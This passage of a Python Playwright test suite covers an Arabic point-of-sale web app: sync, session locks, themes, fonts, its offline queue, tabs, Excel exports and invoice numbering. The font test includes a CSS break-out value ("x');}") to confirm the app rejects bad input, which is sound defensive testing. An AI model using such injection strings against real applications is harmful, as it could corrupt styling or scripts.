    r = pg.evaluate(r"""()=>{const d=Object.getOwnPropertyDescriptor(Navigator.prototype,'userAgent');const set=u=>Object.defineProperty(navigator,'userAgent',{value:u,configurable:true});
      set('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15');const a=deskTip();
      set('Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36');const b=deskTip();
      delete navigator.userAgent;return [a,b]}""")
    assert 'aA' in r[0] and 'سفاري' in r[0], r
    assert '⋮' in r[1] and 'سفاري' not in r[1], r


@test('التلفون: التنزيل الكامل ما بيتكرر بنفس الوقت لنفس الحساب، حساب ثاني ما بياخد بيانات الأول، وبعد رفع العمليات بيجيب التغييرات بس (v346)')
def t_login_dedupe(pg):
    r = pg.evaluate(r"""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms));const o={};window.__idbOK=false;window.__idbC=null;
      localStorage.removeItem('sbcache');localStorage.removeItem('sbfull');localStorage.removeItem('sbfulluid');
      let who='o1';
      const mk=(log,dly)=>{const q=(sel)=>{const st={sel,ops:[]};const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>{log.push(st.sel);const me=who;
          setTimeout(()=>ok(st.sel=='id,data'?{data:(st.ops.find(o=>o[0]=='eq')||[0,[0,'']])[1][1]=='invs'?[{id:me+'-inv',data:{no:1}}]:[],error:null}:{data:[],error:null}),dly)}:(...args)=>{st.ops.push([k,args]);return p},apply:()=>p});return p};
        return {from:()=>({select:s=>q(s)}),rpc:async()=>({data:null,error:null}),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}}};
      const start=async(dly)=>{const log=[];const R={cl:mk(log,dly),cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;const db2=sbDb(R);let got={};
        for(const c of ['invs','items'])db2.collection(c).onSnapshot(s=>{got[c]=s.docs.map(d=>d.id).sort().join()},()=>{});return {R,log,got}};
      /* نفس الحساب: فتح البرنامج بلّش تنزيل كامل، والدخول ما بيعيده */
      STF.uid='o1';who='o1';let a=await start(80);await a.R.sync('o1');await w(300);
      o.same=[a.log.filter(x=>x=='id,data').length,a.got.invs];
      /* حساب ثاني دخل والتنزيل الأول لسا شغّال: نتيجة الأول بتنرمى */
      STF.uid='o1';who='o1';let b=await start(150);await w(20);STF.uid='c2';who='c2';await b.R.sync('c2');await w(400);
      o.other=[b.log.filter(x=>x=='id,data').length,b.got.invs,localStorage.getItem('sbfulluid')];
      /* بعد رفع العمليات (كانت النسخة قديمة): R.sync مش R.reload */
      let n={s:0,r:0};const R=b.R;const s0=R.sync,r0=R.reload;R.sync=async()=>{n.s++};R.reload=async()=>{n.r++};R.stale=true;sbQ.q=[];sbQ.run=false;await sbFlush();o.flush=[n.s,n.r,R.stale];
      R.sync=s0;R.reload=r0;STF.uid=undefined;localStorage.removeItem('sbcache');localStorage.removeItem('sbfull');localStorage.removeItem('sbfulluid');return o}""")
    assert r['same'] == [2, 'o1-inv'], r
    assert r['other'][0] == 4 and r['other'][1] == 'c2-inv' and r['other'][2] == 'c2', r
    assert r['flush'] == [1, 0, False], r


@test('سفاري: قفل جلسة محجوز من صفحة ثانية ما بيعلّق البرنامج')
def t_safari_lock(pg):
    """v346: صفحة ثانية (مجمّدة بالخلفية بسفاري) ماسكة قفل جلسة Supabase ← الصفحة الجديدة ما بتعلق على «جاري التحميل»"""
    pg.add_script_tag(path=str(HTML.parent / 'lib' / 'supabase.min.js'))  # من file: ما بيتحمّل بالبصمة (crossorigin)
    r = pg.evaluate(r"""async()=>{const o={};const nm='lock:sb-x-auth-token';
      navigator.locks.request(nm,{mode:'exclusive'},()=>new Promise(()=>{}));await new Promise(r=>setTimeout(r,50));
      await sbLib();
      /* المكتبة لحالها (زي v345): بتستنى للأبد */
      const old=window.supabase.createClient('https://x.supabase.co','k',{auth:{persistSession:true,autoRefreshToken:false,storage:window.localStorage}});
      o.old=await Promise.race([old.auth.getSession().then(()=>'ok'),new Promise(r=>setTimeout(()=>r('hang'),5000))]);
      const t=Date.now();let m='';
      try{await sbClient({url:'https://x.supabase.co',key:'k',users:1})}catch(e){m=String(e.message||e)}
      o.now=[m,Date.now()-t<4500];
      /* حارس الفتح: بعد 7 ثواني بيكتب المرحلة، وبعد 20 بيفتح شاشة الدخول (الوقت مسرّع هون) */
      const li=V.li,mr=V.mr,st=window.setTimeout;V.li=null;V.mr=false;V.lgm='';lgUpdate();window.__bst='session';
      window.setTimeout=(f,ms)=>st(f,(ms||0)/100);sbBootWatch.on=0;sbBootWatch();window.setTimeout=st;
      await new Promise(r=>st(r,150));o.stage=(document.querySelector('#lg .box .mut')||{}).textContent;
      await new Promise(r=>st(r,250));o.after=[V.mr,V.lgm!='load'];
      V.li=li;V.mr=mr;lgUpdate();return o}""")
    assert r['old'] == 'hang', r
    assert r['now'] == ['login', True], r
    assert r['stage'] == 'جاري التحميل... (جلسة الدخول)', r
    assert r['after'] == [True, True], r


@test('نسخة الشاشة الرئيسية بالآيفون: رقم النسخة تحت «جاري التحميل»، وبعد 10 ثواني زر «إعادة فتح البرنامج»، والـ service worker بيعيد فتح النسخ القديمة (v347)')
def t_boot_fix(pg):
    r = pg.evaluate(r"""async()=>{const w=t=>new Promise(r=>setTimeout(r,t));const o={};const li=V.li,mr=V.mr;
      V.li=null;V.mr=false;V.lgm='';lgUpdate();await w(50);
      o.ver=(document.getElementById('lgver')||{}).textContent;
      o.a=__bootFix();await w(50);const b=document.getElementById('bootfix');
      o.b=[!!b,!!(b&&b.querySelector('button')),!!(b&&b.textContent.includes('نسخة'))];o.again=__bootFix();
      V.li=li;V.mr=mr;lgUpdate();o.gone=__bootFix();return o}""")
    assert r['ver'] == 'نسخة —', r
    assert r['a'] is True and r['b'] == [True, True, True] and r['again'] is False, r
    assert r['gone'] is False, r
    sw = (HTML.parent / 'sw.js').read_text(encoding='utf-8')
    assert 'const FIXV = 347' in sw and 'w.navigate(w.url)' in sw and 'caches.delete(CACHE)' in sw, 'sw.js'


@test('ثيم «ناعم» Soft UI (v351، v352 صار ثيم ثالث sf): الألواح والأزرار بنفس لون الخلفية وبارزة بظلين، الحقول محفورة، الدفع بلون الثيم بلمعة، بدون توهّج ولا زجاج؛ النهاري والليلي زي ما هم، وزر الليلي بيرجع للناعم')
def t_soft_ui(pg):
    pg.emulate_media(reduced_motion='reduce')  # زر الليلي بيبدّل فوراً (بدون View Transitions)
    r = pg.evaluate("""()=>{saveUI({look:'sf',pri:'#ff3b30'});V.li=true;V.ret=false;A.tab({id:'pos'});V.cart=[];A.add({id:'a'});render(true);
      const c=s=>getComputedStyle(document.querySelector(s)),two=x=>/rgba\\(255, 255, 255, 0\\.92\\) -\\d+px -\\d+px/.test(x)&&/rgba\\(146, 155, 168, 0\\.52\\) \\d+px \\d+px/.test(x);
      const out=[getComputedStyle(document.body,'::after').backgroundImage,two(c('.pr').boxShadow),c('.pr').backgroundColor==c('html').backgroundColor,
        (c('#main .sb').boxShadow.match(/inset/g)||[]).length>=2,two(c('.qa [data-a=close]').boxShadow),/radial-gradient/.test(c('.pr .co').backgroundImage)&&c('.pr .co').backgroundImage.includes('srgb 1 0.231373 0.188235'),
        c('#snv .snv-rail').backdropFilter,two(c('#snv .snv-rail').boxShadow)];
      out.push(document.documentElement.dataset.look);A.snnight();out.push(UI().look,UI().lk0);A.snnight();out.push(UI().look);
      for(const l of ['dk','']){saveUI({look:l});render(true);out.push(/radial-gradient/.test(getComputedStyle(document.body,'::after').backgroundImage),two(c('.pr').boxShadow))}
      saveUI({look:'',pri:'#c8e65a',lk0:''});render(true);return out}""")
    pg.emulate_media(reduced_motion='no-preference')
    assert r == ['none', True, True, True, True, True, 'none', True, 'sf', 'dk', 'sf', 'sf', True, False, True, False], r

@test('ثيم «ملوّن» (v363): زوايا بسلّم واحد (نافذة 28، بطاقة 22، زر 14)، أزرار القرار كبسولة، لكل قسم لونه بالرئيسية والشريط، بدون ضبابية، شاشة البيع خلفيتها سادة، ولونك القديم بيرجع لما تطلع منه')
def t_color_theme(pg):
    pg.emulate_media(reduced_motion='reduce')
    r = pg.evaluate("""()=>{const old=UI();saveUI({look:'',pri:'#c8e65a',pc:'',pri0:'',lk0:''});V.li=true;V.ret=false;A.tab({id:'home'});render(true);
      const q=s=>document.querySelector(s),c=s=>getComputedStyle(q(s));lookSet('cl');const out=[document.documentElement.dataset.look,UI().pri,localStorage.getItem('look')];
      const t=[...document.querySelectorAll('.d35act .hmc')].map(x=>getComputedStyle(x).backgroundImage);out.push(t.length,new Set(t).size,c('.d35act .hmc').borderTopLeftRadius,/radial/.test(getComputedStyle(document.body,'::after').backgroundImage));
      out.push(c('.d35k .d35c').backgroundImage.includes('linear-gradient'),c('.d35act .hmc b').color);
      snGo('^stock');out.push(c('#snv .snv-ri.cur').color,c('.sngg button svg').color);
      sure('t','m','ok',()=>{});out.push(c('#m .box').borderTopLeftRadius,c('#m .box').backdropFilter,c('#m .row .pri').borderTopLeftRadius,c('#m .row button:not(.pri)').borderTopLeftRadius);q('#m #no').click();
      A.tab({id:'pos'});V.cart=[];A.add({id:'a'});render(true);out.push(getComputedStyle(document.body,'::after').backgroundImage,c('.pr .acu').marginLeft);
      saveUI({pri:'#0a84ff'});A.snnight();out.push(UI().look,UI().pri,UI().lk0);A.snnight();out.push(UI().look,UI().pri);lookSet('');out.push(UI().pri);
      put('meta','ui',{...old,look:'',pri:'#c8e65a',lk0:''});V.cart=[];render(true);return out}""")
    pg.emulate_media(reduced_motion='no-preference')
    assert r == ['cl', '#6a5cf5', 'cl', 5, 5, '22px', True, True, 'rgb(255, 255, 255)', 'rgb(28, 98, 209)', 'rgb(28, 98, 209)',
                 '28px', 'none', '999px', '999px', 'none', '0px', 'dk', '#c8e65a', 'cl', 'cl', '#0a84ff', '#c8e65a'], r

@test('خط البرنامج (v366): اختيار الخط العربي والإنجليزي من المظهر، بيتطبّق على كل الشاشات وبشاشة الدخول، بينحفظ، الخطوط من ملفات البرنامج، والرجوع للأصلي')
def t_app_font(pg):
    r = pg.evaluate("""async()=>{const old=UI(),q=s=>document.querySelector(s),ff=s=>getComputedStyle(typeof s=='string'?q(s):s).fontFamily,o={};
      saveUI({fa:'',fe:''});V.li=true;V.admOk=true;snGo('@pgset');render(true);
      o.def=[ff(document.body).includes('pf-'),document.querySelectorAll('.fng').length,document.querySelectorAll('.fnb').length,document.querySelectorAll('.fnb.on').length];const base=ff(document.body);
      q('.fnb[data-k=fa][data-id=cairo]').click();o.ar=[UI().fa,ff(document.body).startsWith('pf-cairo'),ff(q('.fnb[data-k=fa][data-id=""] b')).includes('pf-'),ff(q('.fnb[data-k=fe][data-id=""] b')).startsWith('pf-cairo')];
      q('.fnb[data-k=fe][data-id=inter]').click();o.en=[UI().fe,ff(document.body).replace(/["']/g,'').startsWith('pf-inter, pf-cairo, '),[...document.querySelectorAll('.fnb.on')].map(x=>x.dataset.id).join(),localStorage.getItem('fa'),localStorage.getItem('fe')];
      const L=await Promise.all([document.fonts.load("600 16px 'pf-cairo'",'قميص'),document.fonts.load("400 16px 'pf-inter'",'Shirt 5')]);o.load=L.map(x=>x.length);
      const F=[];for(const [k] of FNA)for(const w of [400,700])F.push(document.fonts.load(w+" 16px 'pf-"+k+"'",'قميص 5A'));for(const [k] of FNE)for(const w of [400,700])F.push(document.fonts.load(w+" 16px 'pf-"+k+"'",'5A'));
      o.all=await Promise.all(F).then(x=>x.every(y=>y.length>0),e=>String(e));o.src=/https?:/.test(q('#fntcss').textContent);
      A.tab({id:'pos'});V.cart=[];A.add({id:'a'});render(true);o.pos=['#q','.pr .ft button','#snv'].map(s=>ff(s).replace(/["']/g,'').startsWith('pf-inter, pf-cairo'));V.cart=[];
      V.li=false;const mr=V.mr;V.mr=false;document.documentElement.style.removeProperty('--fu');applyUI();o.boot=ff(document.body).includes('pf-cairo');V.mr=mr;V.li=true;
      saveUI({fa:"x');}",fe:'nope'});o.bad=ff(document.body)==base;saveUI({fa:'',fe:''});o.back=[ff(document.body)==base,localStorage.getItem('fa')];
      put('meta','ui',{...old,fa:'',fe:''});A.tab({id:'home'});render(true);return o}""")
    assert r['def'] == [False, 2, 22, 2] and r['ar'] == ['cairo', True, False, True], r
    assert r['en'] == ['inter', True, 'cairo,inter', 'cairo', 'inter'] and r['load'] == [1, 1] and r['all'] is True and not r['src'], r
    assert r['pos'] == [True] * 3 and r['boot'] and r['bad'] and r['back'] == [True, ''], r

@test('ملء الشاشة (v363): زر بالشريط الجانبي بيدخل وبيطلع، وأيقونته واسمه بيتغيّروا')
def t_fullscreen(pg):
    r = pg.evaluate("""async()=>{V.li=true;A.tab({id:'pos'});render(true);const q=()=>document.querySelector('#snv .snv-fs'),w=ms=>new Promise(r=>setTimeout(r,ms));if(!document.fullscreenEnabled)return 'off';
      const E=Element.prototype,r0=E.requestFullscreen,x0=document.exitFullscreen;let el=null;Object.defineProperty(document,'fullscreenElement',{configurable:true,get:()=>el});
      const ch=()=>document.dispatchEvent(new Event('fullscreenchange'));E.requestFullscreen=async function(){el=this;ch()};document.exitFullscreen=async()=>{el=null;ch()};
      const out=[q().title];q().click();await w(30);out.push(el==document.documentElement,q().title);q().click();await w(30);out.push(el,q().title);
      E.requestFullscreen=r0;document.exitFullscreen=x0;delete document.fullscreenElement;return out}""")
    assert r == 'off' or r == ['ملء الشاشة', True, 'خروج من ملء الشاشة', None, 'ملء الشاشة'], r

@test('طابور العمليات (v354): بـ IndexedDB مع نسخة بـ localStorage، بالفتح بياخذ الأحدث، الطابور القديم بيتنقل بدون ما يضيع، العمليات اللي على جنب بتنضم بدون تكرار، وتنبيه لما الحفظ يفشل بالمكانين')
def t_queue_idb(pg):
    r = pg.evaluate(r"""async()=>{const o={};const LS=localStorage,set0=Storage.prototype.setItem;
      const idbQ=()=>sbQidb('readonly',st=>st.get('q')).then(x=>x.result);
      const op=n=>({t:'set',c:'items',id:'i'+n,o:{n}});
      /* 1) طابور قديم بـ localStorage بس (زي النسخ قبل v354) ← بينتقل كامل */
      LS.setItem('sbq',JSON.stringify([op(1),op(2)]));LS.removeItem('sbqt');sbQ.ready=false;
      o.mig=await sbQload();await sbQ.wp;const r1=await idbQ();o.migIdb=[r1.q.length,r1.q.every(x=>!!x.qid),!!LS.getItem('sbqt')];
      /* 2) localStorage امتلى: العملية بتنحفظ بـ IndexedDB، وبالفتح بياخذ الأحدث (IndexedDB) */
      Storage.prototype.setItem=function(k,v){if(k=='sbq'||k=='sbqt')throw new Error('quota');return set0.call(this,k,v)};
      sbQ.q.push(op(3));sbQsave();await sbQ.wp;o.lsFail=[sbQ.ls,sbQ.db,JSON.parse(LS.getItem('sbq')).length];
      Storage.prototype.setItem=set0;sbQ.ready=false;o.afterLsFail=await sbQload();
      /* 3) نسخة قديمة من البرنامج كتبت localStorage بعدنا (البصمة مش مطابقة) ← بياخذ localStorage */
      await sbQ.wp;LS.setItem('sbq',JSON.stringify([op(7),op(8),op(9),op(10)]));sbQ.ready=false;o.oldWrote=await sbQload();
      /* 4) عمليات على جنب من تبويب ثاني: بتنضم مرة وحدة، واللي انرفعت قبل (sbqdone) ما بترجع */
      await sbQ.wp;LS.setItem('sbqdone',JSON.stringify(['qDONE']));
      LS.setItem('sbqo:tabX',JSON.stringify([{...op(20),qid:'qNEW'},{...op(21),qid:'qDONE'},sbQ.q[0]]));
      sbQ.ready=false;o.adopt=await sbQload();o.orphGone=LS.getItem('sbqo:tabX')===null;
      /* 5) الحفظ فشل بالمكانين ← sbQbad + تنبيه */
      await sbQ.wp;let warned='';const t0=window.toast;window.toast=m=>{warned=m};
      Storage.prototype.setItem=function(k,v){if(k=='sbq'||k=='sbqt')throw new Error('quota');return set0.call(this,k,v)};
      const dbp=sbQ.dbp;sbQ.dbp=Promise.resolve(null);sbQ.warn=0;sbQ.q.push(op(30));sbQsave();await sbQ.wp.catch(()=>{});
      o.bad=[sbQbad(),warned.includes('تعذر حفظ العمليات')];
      Storage.prototype.setItem=set0;sbQ.dbp=dbp;window.toast=t0;sbQsave();await sbQ.wp;o.ok=sbQbad();
      /* 6) الرجوع للحفظ غير الذري بس لما الدالة مش موجودة */
      o.nofn=[sbNoFn({code:'PGRST202',message:'Could not find the function'}),sbNoFn({code:'42883'}),sbNoFn({code:'23505',message:'duplicate'}),sbNoFn({message:'Failed to fetch'}),sbNoFn(null)];
      sbQ.q=[];sbQsave();return o}""")
    assert r['mig'] == 2 and r['migIdb'] == [2, True, True], r
    assert r['lsFail'] == [False, True, 2] and r['afterLsFail'] == 3, r
    assert r['oldWrote'] == 4, r
    assert r['adopt'] == 5 and r['orphGone'] is True, r
    assert r['bad'] == [True, True] and r['ok'] is False, r
    assert r['nofn'] == [True, True, False, False, False], r


@test('تبويب واحد بس (v354): التبويب الثاني بتطلعله شاشة «مفتوح في تبويب آخر»، «استخدمه هنا» بياخذ البرنامج بهدوء، ولو التبويب الأول ما رد (مجمّد) بياخذه غصب، والأول بيوقف')
def t_one_tab(pg):
    ctx = pg.context
    def page():
        p = ctx.new_page(); p.route('**/*', lambda r: r.abort() if not r.request.url.startswith('file:') else r.continue_())
        p.goto(URL); p.wait_for_timeout(2500); return p
    st = lambda p: p.evaluate("()=>{const g=document.getElementById('tabgate');return [sbTab.own,sbTab.lost,g?g.querySelector('h3').textContent:'']}")
    assert st(pg) == [True, False, ''], st(pg)
    p2 = page()
    assert st(p2) == [False, False, 'البرنامج مفتوح في تبويب أو نافذة أخرى'], st(p2)
    p2.click('#tabgate button'); p2.wait_for_timeout(1500)
    assert st(p2) == [True, False, ''], st(p2)
    assert st(pg) == [False, True, 'تم فتح البرنامج في تبويب أو نافذة أخرى'], st(pg)
    # التبويب الثاني ما بيرد (مجمّد): بعد 6 ثواني بياخذه غصب
    p3 = page()
    p2.evaluate("()=>{sbTab.bc.onmessage=null}")
    p3.click('#tabgate button'); p3.wait_for_timeout(8000)
    assert st(p3)[0] is True and st(p3)[2] == '', st(p3)
    assert st(p2)[:2] == [False, True], st(p2)
    # التبويب اللي خسر البرنامج ما بيكتب فوق الطابور
    r = p2.evaluate("()=>{sbQ.ready=true;sbQ.q=[{t:'set',c:'items',id:'zz',o:{}}];sbQsave();return [localStorage.getItem('sbq'),!!localStorage.getItem('sbqo:'+sbTab.id)]}")
    assert r[0] != '[{"t":"set","c":"items","id":"zz","o":{}}]' and r[1] is True, r
    p2.close(); p3.close()


# v355: بيانات وهمية مشتركة لاختبارات التصدير: بيع مقسوم (كاش 12 + فيزا 100)، مرتجع، فاتورة ملغاة، فاتورة شراء
XDATA = """const t=Date.now();V.li=true;V.unlocked=true;V.admOk=true;
      put('invs','xs1',{no:9001,ts:t,sh:'s1',sn:'iyad',cn:'سامي',cp:'0790000000',lines:[{id:'a',n:'قميص',q:2,p:40,c:9},{id:'b',n:'بنطلون',q:1,p:32,c:1}],total:112,pay:{cash:12,visa:100,click:0,debt:0}});
      put('invs','xr1',{no:1,rs:1,ret:true,ts:t+1000,sh:'s1',lines:[{id:'a',n:'قميص',q:1,p:15,c:9}],total:15,pay:{cash:15}});
      put('invs','xv1',{no:9002,ts:t+2000,sh:'s1',void:1,vt:t+3000,lines:[],total:0,pay:{}});
      put('purchases','xp1',{no:7,ts:t,sup:'مورد',lines:[{id:'a',n:'قميص',q:3,p:9}],total:27});"""
XREAD = """const wb=await XLSX.read(new Uint8Array(await got.arrayBuffer()),{type:'array'}),sh=n=>XLSX.utils.sheet_to_json(wb.Sheets[n]||{},{header:1,defval:''});"""

@test('تصدير كل البيانات للنقل: الأوراق كلها، الدفع المقسوم كل جزء بعموده، المرتجع بالسالب، الملغاة بصفر، وسطور الفاتورة بتجمع لإجماليها (v355)')
def t_full_export(pg):
    r = pg.evaluate("""async()=>{""" + XDATA + """
      let f=null;const old=window.dlSave;window.dlSave=async o=>{f=o};try{await A.fullx()}finally{window.dlSave=old}
      if(!f)return 'no file';const got=f.data;""" + XREAD + """
      const iv=sh('الفواتير'),H=iv[0],row=no=>iv.find(x=>String(x[1])==no),c=k=>H.indexOf(k),ln=sh('سطور الفواتير');
      const s1=row('9001'),r1=iv.find(x=>x[0]=='مرتجع'),v1=row('9002');
      const sum1=ln.filter(x=>String(x[1])=='9001').reduce((a,x)=>a+x[9],0);
      return {name:/^POS-all-data-\\d{4}-\\d{2}-\\d{2}\\.xlsx$/.test(f.filename),sheets:wb.SheetNames.join('|'),
        split:[s1[c('النوع')],s1[c('كاش')],s1[c('فيزا')],s1[c('CliQ')],s1[c('الإجمالي')],s1[c('البائع')],s1[c('هاتف العميل')]],
        ret:[r1[c('كاش')],r1[c('الإجمالي')],r1[c('التكلفة')]],void:[v1[c('النوع')],v1[c('الإجمالي')]],
        date:/^\\d{4}-\\d{2}-\\d{2} \\d{2}:\\d{2}$/.test(s1[c('التاريخ والوقت')]),sum1,
        retq:ln.find(x=>x[0]=='مرتجع')[6],pur:sh('المشتريات').length,items:sh('المواد').length,
        guide:sh('شرح').length>5,box:sh('الصناديق')[1][4]}}""")
    assert r['name'] and r['date'], r
    assert r['sheets'] == 'الفواتير|سطور الفواتير|المشتريات|المواد|الصناديق|العملاء|ديون الزبائن|المصاريف|شرح', r
    assert r['split'] == ['بيع', 12, 100, 0, 112, 'iyad', '0790000000'], r
    assert r['ret'] == [-15, -15, -9] and r['void'] == ['ملغاة', 0] and r['retq'] == -1, r
    assert abs(r['sum1'] - 112) < 0.001 and r['pur'] == 2 and r['items'] == 4 and r['guide'], r
    # الصندوق s1 مفتوح: الكاش = 12 − 15 (المرتجع)، والملغاة ما بتنحسب
    assert r['box'] == -3, r

@test('Excel المحاسبة: كاش وفيزا وCliQ ودين كل واحد بعمود (مش نص)، والتاريخ ثابت، والملغاة ما بتطلع ولا بتنعدّ (v355)')
def t_acc_export_cols(pg):
    r = pg.evaluate("""async()=>{""" + XDATA + """
      V.af=V.at=dkey(t);let f=null;const old=window.dlSave;window.dlSave=async o=>{f=o};try{await A.accx()}finally{window.dlSave=old}
      if(!f)return 'no file';const got=f.data;""" + XREAD + """
      const s=sh('فواتير المبيعات'),rt=sh('المردودات'),R=accCalc(...accRange());
      return {h:s[0].join('|'),rows:s.length,r1:s[1].slice(2,7),date:/^\\d{4}-\\d{2}-\\d{2} \\d{2}:\\d{2}$/.test(s[1][1]),
        rh:rt[0].join('|'),rr:rt[1].slice(2,6),n:R.n,shN:shiftTot('s1').n}}""")
    assert r['h'] == 'رقم|التاريخ|كاش|فيزا|CliQ|دين|الإجمالي|الربح' and r['rows'] == 2 and r['date'], r
    assert r['r1'] == [12, 100, 0, 0, 112], r
    assert r['rh'] == 'رقم|التاريخ|كاش|فيزا|CliQ|القيمة|التكلفة' and r['rr'] == [15, 0, 0, 15], r
    assert r['n'] == 1 and r['shN'] == 2, r

@test('ورقة إغلاق الصندوق: المرتجع بالسالب بكل أعمدة الدفع، الملغاة مكتوبة «ملغاة» وما بتنعدّ، وورقة الديون موجودة (v355)')
def t_close_sheet(pg):
    r = pg.evaluate("""async()=>{""" + XDATA + """
      put('custs','cu1',{name:'زبون',bal:5});let fs=null;const old=BK.save;BK.save=async x=>{fs=x};
      try{await backupClose('s1',{...D.shifts.s1,close:t+5000,sum:shiftTot('s1')})}finally{BK.save=old}
      const x=(fs||[]).find(a=>/Report\\.xlsx$/.test(a[0]));if(!x)return 'no report';const got=x[1];""" + XREAD + """
      const iv=sh('الفواتير'),rt=iv.find(a=>a[2]=='مرتجع'),vd=iv.find(a=>String(a[0])=='9002'),cnt=sh('ملخص الصندوق').find(a=>a[0]=='عدد الفواتير');
      return {sheets:wb.SheetNames.join('|'),ret:rt.slice(3,8),void:vd[2],cnt:cnt[1],debt:sh('الديون')[1]}}""")
    assert r['sheets'] == 'ملخص الصندوق|الفواتير|تفاصيل المواد|المخزون|الديون', r
    assert r['ret'] == [-15, 0, 0, 0, -15] and r['void'] == 'ملغاة' and r['cnt'] == 2 and r['debt'] == ['زبون', 5], r

@test('الإنجليزي: زر «تصدير كل البيانات» وأوراق الملف بالإنجليزي (v355)')
def t_en_fullx(pg):
    r = pg.evaluate("""async()=>{""" + XDATA + """
      saveUI({lang:'en'});I18N.sync('en');A.tab({id:'acc'});render(true);await new Promise(r=>setTimeout(r,80));
      const b=document.querySelector('[data-a=fullx]').textContent.trim();
      let f=null;const old=window.dlSave;window.dlSave=async o=>{f=o};try{await A.fullx()}finally{window.dlSave=old;saveUI({lang:'ar'});I18N.sync('ar')}
      const got=f.data;""" + XREAD + """
      return [b,wb.SheetNames.join('|'),sh('Invoices')[0].slice(0,8).join('|')]}""")
    assert r[0] == 'Export all data (for migration)', r
    assert not any('\u0600' <= ch <= '\u06ff' for ch in r[1] + r[2]), r


@test('رقم الفاتورة متسلسل بدون حجز (v372)، والبيع والإغلاق بيوصلوا قاعدة البيانات قبل نافذة الطباعة، مع تأكيد على الشاشة، وبدون نت بيتنبّه وما بيستنى')
def t_no_blocks_direct(pg):
    r = pg.evaluate(r"""async()=>{const o={},W=n=>new Promise(r=>setTimeout(r,n)),LS=localStorage,db0=db,p0=window.print,t0=window.toast,bk0=window.cloudBackup,bc0=window.backupClose;V.li=true;
      for(let n=4900;n<=4993;n++)D.invs['o'+n]={no:n,ts:n,lines:[],total:0,pay:{}};D.invs.r1={no:336,rs:1,ret:true,ts:1,lines:[],total:0,pay:{}};
      /* حجز محفوظ من النسخة القديمة ما بيأثر */
      LS.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',users:1}));LS.setItem('invblk',JSON.stringify({u:'https://x.supabase.co',d:STF.dev(),sale:[{f:5012,t:5061}],ret:[{f:401,t:420}]}));
      o.no=[nextNo(),retNo()];LS.removeItem('sbcfg');LS.removeItem('invblk');
      const log=[];let delay=350,dup=false;const chain=res=>{const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>ok(res()):(...a)=>p,apply:()=>p});return p};
      const cl={rpc:async(fn,a)=>{await W(delay);const res=[];for(const x of a.p_ops||[]){if(x.c=='invs'){const d={...x.o,no:dup?x.o.no+1:x.o.no};log.push('server inv '+d.no);res.push({c:'invs',id:x.id,data:d})}else if(x.c=='shifts')log.push('server shift '+!!x.o.close)}return{data:res,error:null}},
        from:()=>chain(()=>({data:[],error:null})),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}};
      const R={cl,cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;window.__noBatch=false;window.SBOFF=false;const real=sbDb(R);
      db={collection:c=>/^(invs|shifts|items)$/.test(c)?real.collection(c):{doc:()=>({set:async()=>{},delete:async()=>{}})}};
      real.collection('invs').onSnapshot(s=>s.docs.forEach(d=>{D.invs[d.id]=d.data()}),()=>{});real.collection('items').onSnapshot(()=>{},()=>{});real.collection('shifts').onSnapshot(()=>{},()=>{});await W(150);
      window.print=()=>log.push('print '+(/4994|4995|4996|4997/.exec(document.getElementById('rc').textContent)||['closing'])[0]);window.toast=m=>log.push('toast '+m);window.cloudBackup=async()=>{};window.backupClose=()=>{};
      put('shifts','sh9',{open:Date.now(),oa:0,no:1});await W(500);log.length=0;
      const em=()=>document.querySelector('#sdn em')?.textContent;
      const sell=()=>{V.cart=[];A.add({id:'a'});const pt=A.ptype,ci=A.cinfo;A.ptype=cb=>cb({cash:15});A.cinfo=(x,g)=>g(x);A.save(null,1);A.ptype=pt;A.cinfo=ci};
      sell();o.first=em();await W(900);o.sale=log.filter(x=>!x.startsWith('toast')).join('|');o.done=em();
      /* نفس الرقم من جهاز ثاني: بينطبع الرقم النهائي */
      log.length=0;dup=true;sell();await W(900);dup=false;o.dup=log.filter(x=>!x.startsWith('toast')).join('|');o.dupTxt=/4996/.test(document.getElementById('sdn').textContent);
      /* الإغلاق */
      log.length=0;V.cnt=30;A.doclose();await W(900);o.close=log.filter(x=>!/لم تظهر/.test(x)).join('|');
      /* السيرفر ما بيرد: الطباعة بعد 3 ثواني أكثر إشي */
      delay=9000;put('shifts','sh10',{open:Date.now(),oa:0,no:2});log.length=0;const T=performance.now();sell();while(!log.some(x=>x.startsWith('print'))&&performance.now()-T<6000)await W(50);const dt=performance.now()-T;o.slow=[dt>2500&&dt<4500,log.some(x=>x.startsWith('server inv'))];
      window.SBR=null;db=db0;window.print=p0;window.toast=t0;window.cloudBackup=bk0;window.backupClose=bc0;sbQ.q=[];return o}""")
    assert r['no'] == [4994, 337], r
    assert r['first'] == 'جاري الحفظ في قاعدة البيانات…' and r['done'] == '✓ وصلت قاعدة البيانات', r
    assert r['sale'] == 'server inv 4994|print 4994', r
    assert r['dup'] == 'server inv 4996|print 4996' and r['dupTxt'], r
    assert r['close'] == 'server shift true|toast تم إغلاق الصندوق ✓ ووصل إلى قاعدة البيانات|print closing', r
    assert r['slow'] == [True, False], r
# v373: الكبس الحقيقي من الكيبورد (مش A.…) لأن الأخطاء كانت بترتيب أحداث المتصفح
WIN = "()=>{const m=document.querySelector('#m');return m.style.display=='flex'?m.innerText:''}"
def _pos(pg):
    pg.evaluate("()=>{V.li=true;document.querySelector('#lg').style.display='none';V.tab='pos';window.printClosing=()=>{};render(true)}"); pg.wait_for_timeout(200)
def _scan(pg, code):
    pg.evaluate("""c=>{const go=k=>{const t=document.activeElement||document.body,ev=new KeyboardEvent('keydown',{key:k,bubbles:true,cancelable:true});
      if(t.dispatchEvent(ev)&&k.length==1&&t.tagName=='INPUT'){t.value+=k;t.dispatchEvent(new Event('input',{bubbles:true}))}};for(const k of c)go(k);go('Enter')}""", code); pg.wait_for_timeout(200)

